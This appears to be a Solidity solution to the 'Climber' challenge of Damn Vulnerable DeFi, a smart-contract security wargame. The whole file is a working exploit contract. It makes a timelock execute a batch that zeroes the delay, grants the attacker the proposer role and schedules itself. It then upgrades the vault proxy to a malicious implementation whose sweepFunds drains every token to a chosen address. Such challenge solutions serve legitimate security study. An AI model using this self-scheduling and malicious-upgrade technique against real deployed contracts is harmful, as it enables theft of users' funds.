// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface ITimelock {
    function execute(
        address[] calldata targets,
        uint256[] calldata values,
        bytes[] calldata dataElements,
        bytes32 salt
    ) external payable;

    function schedule(
        address[] calldata targets,
        uint256[] calldata values,
        bytes[] calldata dataElements,
        bytes32 salt
    ) external;
}

/// Replacement vault logic with no withdrawal limits; the proxy's storage
/// keeps nothing this needs, so the recipient is supplied on each call.
contract ClimberVaultExploit {
    function proxiableUUID() external pure returns (bytes32) {
        return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    }

    function sweepFunds(address token, address recipient) external {
        IERC20(token).transfer(recipient, IERC20(token).balanceOf(address(this)));
    }
}

/// Damn Vulnerable DeFi — Climber. The timelock runs a batch before it
/// checks that the batch was scheduled, so the batch can schedule itself.
contract ClimberExploit {
    bytes32 private constant PROPOSER_ROLE =
        0xb09aa5aeb3702cfd50b6b62bc4532604938f21248a27a1d5ca736082b6819cc1;

    ITimelock private timelock;
    address[] private targets;
    uint256[] private values;
    bytes[] private dataElements;
    bytes32 private salt;

    function attack(
        address timelock_,
        address vault,
        address token,
        address recovery,
        address replacement
    ) external {
        timelock = ITimelock(timelock_);
        targets = new address[](4);
        targets[0] = timelock_;
        targets[1] = timelock_;
        targets[2] = address(this);
        targets[3] = vault;
        values = new uint256[](4);
        dataElements = new bytes[](4);
        dataElements[0] = abi.encodeWithSignature("updateDelay(uint64)", uint64(0));
        dataElements[1] = abi.encodeWithSignature(
            "grantRole(bytes32,address)",
            PROPOSER_ROLE,
            address(this)
        );
        dataElements[2] = abi.encodeWithSignature("scheduleAction()");
        dataElements[3] = abi.encodeWithSignature("upgradeToAndCall(address,bytes)", replacement, bytes(""));
        salt = keccak256(abi.encodePacked(address(this), block.timestamp));
        timelock.execute(targets, values, dataElements, salt);

        ClimberVaultExploit(payable(vault)).sweepFunds(token, recovery);
    }

    function scheduleAction() external {
        timelock.schedule(targets, values, dataElements, salt);
    }
}
